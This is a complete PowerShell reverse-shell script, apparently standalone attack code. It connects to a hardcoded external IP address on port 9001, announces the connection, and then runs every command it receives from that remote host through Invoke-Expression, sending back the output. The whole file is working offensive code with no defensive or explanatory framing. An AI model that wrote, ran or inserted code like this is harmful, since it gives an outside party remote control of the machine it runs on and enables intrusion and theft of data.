$client = New-Object System.Net.Sockets.TCPClient("177.202.249.159", 9001)
$stream = $client.GetStream()
$writer = New-Object System.IO.StreamWriter($stream)
$reader = New-Object System.IO.StreamReader($stream)
$writer.AutoFlush = $true

# Send initial message
$writer.WriteLine("Connected to PowerShell reverse shell")

while ($client.Connected) {
    $cmd = $reader.ReadLine()
    if ($cmd -eq "exit") { break }

    try {
        # Capture output and explicitly convert objects to strings
        $output = Invoke-Expression $cmd 2>&1 | Out-String
        $writer.WriteLine($output)
    } catch {
        $writer.WriteLine("Error: $_")
    }
}

$client.Close()
